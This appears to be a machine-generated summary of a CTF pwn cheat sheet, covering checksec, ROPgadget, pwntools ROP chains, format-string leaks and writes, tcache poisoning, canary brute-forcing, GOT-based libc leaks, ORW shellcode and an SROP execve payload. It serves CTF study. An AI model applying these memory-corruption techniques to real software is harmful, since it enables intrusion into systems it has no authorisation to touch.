# Pwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6D6760845E102D5C`
> Repository: ByamB4/Common-CTF-Challenges
> Original path: pwn/README.md
> Source: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/pwn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Common CTF Challenges
**Difficulty:** 

## Description

Check protections first: RELRO, canary, NX, PIE, file descriptors Identify the libc version/offsets early to avoid wrong gadgets For restricted shellcode (alphanumeric), use dedicated encoders Use one_gadget to find magic gadgets in libc

## Concept

Check protections first: RELRO, canary, NX, PIE, file descriptors Identify the libc version/offsets early to avoid wrong gadgets For restricted shellcode (alphanumeric), use dedicated encoders Use one_gadget to find magic gadgets in libc

## Objective

Reproduce the documented solution for Pwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Use-After-Free: Access freed memory
- Double Free: Free same chunk twice for tcache poisoning
- Heap Overflow: Overwrite adjacent chunk metadata
- House of Force: Overwrite top chunk size for arbitrary allocation

## Tools

python, pwntools, checksec, objdump, strings, file

## Phases

### analysis: Protections cheatsheet

Perform the documented Protections cheatsheet step.

```bash
# Check binary protections
checksec --file=./binary
```

### analysis: Finding gadgets

Perform the documented Finding gadgets step.

```bash
# ROPgadget
ROPgadget --binary ./binary --ropchain

# ropper
ropper --file ./binary --search "pop rdi"

# one_gadget (magic gadgets in libc)
one_gadget ./libc.so.6
```

### analysis: pwntools ROP

Perform the documented pwntools ROP step.

```python
from pwn import *

elf = ELF('./binary')
rop = ROP(elf)

# Find gadgets
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]

# Build chain
rop.call('puts', [elf.got.puts])
rop.call('main')
payload = flat({offset: rop.chain()})
```

### analysis: Leaking values

Perform the documented Leaking values step.

```python
# Leak stack values
for i in range(1, 20):
    payload = f"%{i}$p"
    # Send and check output
```

### analysis: Writing values

Perform the documented Writing values step.

```python
from pwn import *

# Using fmtstr_payload
payload = fmtstr_payload(offset, {target_addr: value}, numbwritten=0)

# Manual write (write 2 bytes at a time)
writes = {addr: val & 0xffff, addr+2: (val >> 16) & 0xffff}
```

### analysis: tcache poisoning (glibc 2.27+)

Perform the documented tcache poisoning (glibc 2.27+) step.

Documented artifact:
1. Allocate chunk A and chunk B
2. Free B, then free A
3. Overwrite A's fd pointer (use-after-free)
4. Allocate twice - second allocation at arbitrary address

### exploitation: Stack Canary Bypass

Perform the documented Stack Canary Bypass step.

```python
# Leak canary with format string
payload = b"%17$p"  # Adjust offset for your binary

# Brute force (forking server)
for byte in range(256):
    # Send partial overflow with guessed byte
    # Check if crash occurs
```

### analysis: Information leaks

Perform the documented Information leaks step.

```python
# Leak libc address from GOT
rop.call('puts', [elf.got.puts])
libc_leak = u64(io.recv(6).ljust(8, b'\x00'))
libc.address = libc_leak - libc.sym.puts
```

### exploitation: Seccomp Bypass

Perform the documented Seccomp Bypass step.

```bash
# Dump seccomp rules
seccomp-tools dump ./binary
```

### exploitation: ORW (open-read-write) shellcode

Perform the documented ORW (open-read-write) shellcode step.

```python
from pwn import *

# When execve is blocked
shellcode = shellcraft.open('flag.txt')
shellcode += shellcraft.read('rax', 'rsp', 100)
shellcode += shellcraft.write(1, 'rsp', 100)
```

### analysis: SROP (Sigreturn-Oriented Programming)

Perform the documented SROP (Sigreturn-Oriented Programming) step.

```python
from pwn import *

frame = SigreturnFrame()
frame.rax = constants.SYS_execve
frame.rdi = binsh_addr
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_addr

payload = b'A' * offset + p64(mov_rax_15) + p64(syscall) + bytes(frame)
```

### analysis: Useful Commands

Perform the documented Useful Commands step.

```bash
# Find offset to return address
cyclic 200
# After crash, check RSP value
cyclic -l 

# Find string in binary
strings -t x ./binary | grep "flag"

# Find functions
objdump -t ./binary | grep "win"

# Find RWX sections
readelf -l ./binary | grep -A1 LOAD
```

## Source

- Repository: `ByamB4/Common-CTF-Challenges`
- Path: `pwn/README.md`
- Commit: `fa3d3f5fd43e723c163ef2fe568c6c724091745f`
- URL: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/pwn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
